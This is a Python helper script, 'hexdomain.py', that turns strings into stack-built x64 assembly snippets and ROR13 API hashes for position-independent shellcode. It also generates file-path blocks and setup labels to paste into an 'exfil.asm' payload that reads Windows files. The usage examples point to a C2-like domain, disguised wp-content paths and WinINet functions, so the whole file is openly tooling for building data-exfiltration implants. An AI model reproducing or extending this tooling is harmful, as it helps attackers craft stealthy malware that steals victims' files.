import argparse
import ntpath
import sys

def ror13_hash(name: str) -> int:
    h = 0
    for c in name:
        h = ((h >> 13) | (h << 19)) & 0xFFFFFFFF
        h = (h + ord(c)) & 0xFFFFFFFF
    return h

def string_to_hex_chunks(s: str, chunk_size: int = 8) -> list[tuple[str, int]]:
    s_bytes = s.encode('ascii') + b'\x00'

    chunks = []
    for i in range(0, len(s_bytes), chunk_size):
        chunk = s_bytes[i:i+chunk_size]
        chunk = chunk.ljust(chunk_size, b'\x00')

        hex_val = 0
        for j, byte in enumerate(chunk):
            hex_val |= byte << (j * 8)

        if hex_val <= 0xFFFF:
            fmt = "04x"
        elif hex_val <= 0xFFFFFFFF:
            fmt = "08x"
        else:
            fmt = "016x"
        chunks.append((f"0x{hex_val:{fmt}}", len(s_bytes[i:i+chunk_size])))

    return chunks

def generate_asm(label: str, s: str, base_offset: int = 128):
    chunks = string_to_hex_chunks(s)

    print(f"{label}:")

    offset = base_offset
    for i, (hex_val, byte_count) in enumerate(chunks):
        val = int(hex_val, 16)
        if val == 0:
            print(f"    xor eax, eax")
            print(f"    mov [rbp - {offset}], rax")
        else:
            print(f"    mov rax, {hex_val}")
            print(f"    mov [rbp - {offset}], rax")

        offset -= 8

    print(f"    lea rdx, [rbp - {base_offset}]")
    print()


def generate_copy_paste_asm(
    label: str,
    s: str,
    base_offset: int,
    lea_register: str,
):
    chunks = string_to_hex_chunks(s)

    print(f"{label}:")

    offset = base_offset
    for hex_val, _ in chunks:
        val = int(hex_val, 16)
        if val == 0:
            print(f"    xor eax, eax")
            print(f"    mov [rbp - {offset}], rax")
        else:
            print(f"    mov rax, {hex_val}")
            print(f"    mov [rbp - {offset}], rax")
        offset -= 8

    print(f"    lea {lea_register}, [rbp - {base_offset}]")
    print()

def generate_many_copy_paste_asm(
    strings: list[str],
    label_prefix: str,
    base_offset: int,
    offset_step: int,
    lea_register: str,
):
    for idx, value in enumerate(strings):
        generate_copy_paste_asm(
            f"{label_prefix}_{idx}",
            value,
            base_offset=base_offset + (idx * offset_step),
            lea_register=lea_register,
        )

def print_raw_hex(s: str):
    chunks = string_to_hex_chunks(s)

    print(f"\n; \"{s}\" -> {len(s)+1} bytes (including null)")
    print(f"; Memory layout (starting at lowest address):")

    s_bytes = s.encode('ascii') + b'\x00'
    for i, b in enumerate(s_bytes):
        char_repr = chr(b) if 32 <= b < 127 else '\\0' if b == 0 else f'\\x{b:02x}'
        print(f";   offset +{i}: 0x{b:02x} = '{char_repr}'")

    print(f"\n; Hex values for mov instructions:")
    for i, (hex_val, _) in enumerate(chunks):
        chunk_start = i * 8
        chunk_end = min(chunk_start + 8, len(s_bytes))
        chunk_str = s[chunk_start:chunk_end] if chunk_start < len(s) else ""
        print(f";   Chunk {i}: {hex_val}  ; \"{chunk_str}\"")

    return chunks

def print_api_hashes(names: list[str]):
    for name in names:
        h = ror13_hash(name)
        print(f"    mov r8d, 0x{h:08x}")


def _basename_start_index(full_path: str, base_name: str) -> int:
    """Byte index of basename in full_path (ASCII)."""
    if not base_name:
        return 0
    n = len(full_path)
    m = len(base_name)
    if n >= m and full_path[-m:] == base_name:
        return n - m
    idx = full_path.rfind(base_name)
    if idx >= 0:
        return idx
    fl = full_path.lower()
    bl = base_name.lower()
    if n >= m and fl[-m:] == bl:
        return n - m
    idx = fl.rfind(bl)
    if idx >= 0:
        return idx
    raise ValueError(
        f"basename {base_name!r} not found as suffix in path {full_path!r}"
    )


def compute_tight_path_bases(paths: list[str], first_base: int = 256) -> list[int]:
    """
    Stack displacements for each path's first byte: pack qword mov blocks back-to-back
    moving toward lower addresses. Next base = previous_base - 8 * num_qwords.
    """
    bases: list[int] = []
    cursor = first_base
    for path in paths:
        bases.append(cursor)
        n = len(string_to_hex_chunks(path))
        cursor -= 8 * n
    return bases


def generate_exfil_files_bundle(
    paths: list[str],
    bases: list[int],
    setup_labels: tuple[str, ...] | None = None,
):
    """
    Emit mov blocks + setup_* lea/mov lines for load/asm/exfil.asm path layout.

    bases[i] is the rbp displacement of the first byte of path i (same as
    hexdomain --offset for a single string).
    """
    if len(paths) != len(bases):
        raise ValueError("paths and bases must have the same length")
    if setup_labels is None:
        if len(paths) == 3:
            setup_labels = ("setup_jobs", "setup_logs", "setup_errors")
        else:
            setup_labels = tuple(f"setup_path_{i}" for i in range(len(paths)))
    elif len(paths) != len(setup_labels):
        raise ValueError(
            f"paths ({len(paths)}) and setup_labels ({len(setup_labels)}) must match"
        )

    print(
        "; --- Paste into exfil.asm: replace embedded path mov blocks + setup_* lea/mov ---"
    )
    print(
        "; path order: indices match setup_current_target / your jmp table (exfil: "
        "jobs=0, logs=1, errors=2 when using three setup_* labels)"
    )
    print(f"; path-bases: {', '.join(str(b) for b in bases)}")
    print()

    setup_snippets: list[str] = []

    for idx, (path, base_off) in enumerate(zip(paths, bases)):
        label = setup_labels[idx]
        base_name = ntpath.basename(path.replace("/", "\\"))
        if not all(32 <= ord(c) < 127 for c in path):
            raise ValueError(f"path must be ASCII: {path!r}")
        if not all(32 <= ord(c) < 127 for c in base_name):
            raise ValueError(f"basename must be ASCII: {base_name!r}")

        bi = _basename_start_index(path, base_name)
        basename_disp = base_off - bi
        basename_len = len(base_name.encode("ascii"))

        chunks = string_to_hex_chunks(path)
        byte_len = len(path.encode("ascii")) + 1
        last_byte_disp = base_off - (byte_len - 1)

        print(f"; path {idx}: {path!r}")
        print(f";   base rbp displacement (first byte): {base_off}")
        print(
            f";   bytes: {byte_len} (incl. NUL); last byte at [rbp - {last_byte_disp}]"
        )
        print(
            f";   basename {base_name!r} -> lea [rbp - {basename_disp}], len {basename_len}"
        )
        if idx + 1 < len(bases):
            next_base = bases[idx + 1]
            if last_byte_disp < next_base <= base_off:
                print(
                    f";   WARNING: next path base {next_base} falls inside "
                    f"({last_byte_disp}, {base_off}] — overlaps previous path"
                )

        offset = base_off
        for hex_val, _ in chunks:
            val = int(hex_val, 16)
            if val == 0:
                print(f"    xor eax, eax")
                print(f"    mov [rbp - {offset}], rax")
            else:
                print(f"    mov rax, {hex_val}")
                print(f"    mov [rbp - {offset}], rax")
            offset -= 8
        print()

        setup_snippets.append(
            "\n".join(
                [
                    f"{label}:",
                    f"    lea rax, [rbp - {base_off}]",
                    f"    mov [rbp - 288], rax",
                    f"    lea rax, [rbp - {basename_disp}]",
                    f"    mov [rbp - 768], rax",
                    f"    mov qword ptr [rbp - 776], {basename_len}",
                    f"    jmp open_file",
                ]
            )
        )

    print("; --- setup blocks (only if offsets match your exfil.asm slots) ---")
    print()
    for snip in setup_snippets:
        print(snip)
        print()

def build_parser():
    parser = argparse.ArgumentParser(
        description="Generate shellcode-friendly string chunks or ROR13 API hashes."
    )
    parser.add_argument("target", nargs="?", help="String to encode")
    parser.add_argument(
        "--hash",
        nargs="+",
        dest="hash_names",
        help="Generate ROR13 hashes for one or more API names",
    )
    parser.add_argument(
        "--offset",
        type=int,
        default=128,
        help="Base stack offset for generated asm snippets (default: 128)",
    )
    parser.add_argument(
        "--reg",
        default="rdx",
        help="Register used in the copy/paste lea instruction (default: rdx)",
    )
    parser.add_argument(
        "--label",
        default="set_string",
        help="Label name for generated asm snippets (default: set_string)",
    )
    parser.add_argument(
        "--snippet",
        action="store_true",
        help="Also print a copy/paste-ready snippet using --offset/--reg",
    )
    parser.add_argument(
        "--targets",
        nargs="+",
        help="Generate snippets for multiple target strings in one call",
    )
    parser.add_argument(
        "--prefix",
        default="",
        help="Optional prefix applied to each value passed via --targets",
    )
    parser.add_argument(
        "--offset-step",
        type=int,
        default=32,
        help="Offset delta between generated --targets snippets (default: 32)",
    )
    parser.add_argument(
        "--label-prefix",
        default="set_string",
        help="Label prefix used for --targets snippets (default: set_string)",
    )
    parser.add_argument(
        "--files",
        nargs="+",
        metavar="PATH",
        help=(
            "Windows file paths for load/asm/exfil.asm: emit mov [rbp-…] blocks, "
            "basename lea/len math, and setup_* snippets. "
            "Omit --path-bases to pack paths back-to-back from --first-base."
        ),
    )
    parser.add_argument(
        "--path-bases",
        default=None,
        metavar="N,N,...",
        help=(
            "Comma-separated rbp displacements for the first byte of each --files "
            "path. If omitted, bases are computed (each path starts after the previous "
            "path's qword mov block). Use explicit values to match fixed exfil.asm gaps "
            "(e.g. 256,544,608 for three slots)."
        ),
    )
    parser.add_argument(
        "--first-base",
        type=int,
        default=256,
        metavar="N",
        help=(
            "When --path-bases is omitted: rbp displacement of the first byte of the "
            "first path (default: 256). Each following path base = previous - 8*qwords."
        ),
    )
    return parser


def main():
    parser = build_parser()
    args = parser.parse_args()

    if args.hash_names:
        print_api_hashes(args.hash_names)
        return

    if args.files:
        if args.path_bases is None:
            bases = compute_tight_path_bases(args.files, first_base=args.first_base)
        else:
            try:
                bases = [
                    int(x.strip()) for x in args.path_bases.split(",") if x.strip()
                ]
            except ValueError as e:
                parser.error(f"--path-bases: invalid integers: {e}")
            if len(bases) != len(args.files):
                parser.error(
                    f"--files ({len(args.files)} paths) and --path-bases "
                    f"({len(bases)} values) must match"
                )
        try:
            generate_exfil_files_bundle(args.files, bases)
        except ValueError as e:
            parser.error(str(e))
        return

    if args.targets:
        values = [f"{args.prefix}{target}" for target in args.targets]
        if not args.snippet:
            for idx, value in enumerate(values):
                print_raw_hex(value)
                print()
                generate_asm(f"{args.label_prefix}_{idx}", value, base_offset=128)
        else:
            generate_many_copy_paste_asm(
                values,
                label_prefix=args.label_prefix,
                base_offset=args.offset,
                offset_step=args.offset_step,
                lea_register=args.reg,
            )
        return

    if not args.target:
        parser.print_help()
        print()
        print("Examples:")
        print("  python hexdomain.py docs-share.org")
        print("  python hexdomain.py /share/wp-content/data/base --snippet --offset 1024 --reg r8")
        print("  python hexdomain.py --prefix /share/wp-content/data/ --targets base cache sync edge --snippet --offset 1024 --offset-step 32 --reg rax")
        print("  python hexdomain.py --hash LoadLibraryA")
        print("  python hexdomain.py --hash InternetOpenA InternetConnectA")
        print(
            '  python hexdomain.py --files "C:\\\\ProgramData\\\\Events\\\\Jobs.evt" '
            '"C:\\\\ProgramData\\\\Events\\\\Errors.evt" "C:\\\\ProgramData\\\\Events\\\\Logs.evt"'
        )
        return

    target = args.target
    print_raw_hex(target)
    print()
    generate_asm(args.label, target, base_offset=128)
    if args.snippet:
        generate_copy_paste_asm(
            f"{args.label}_snippet",
            target,
            base_offset=args.offset,
            lea_register=args.reg,
        )

if __name__ == "__main__":
    main()
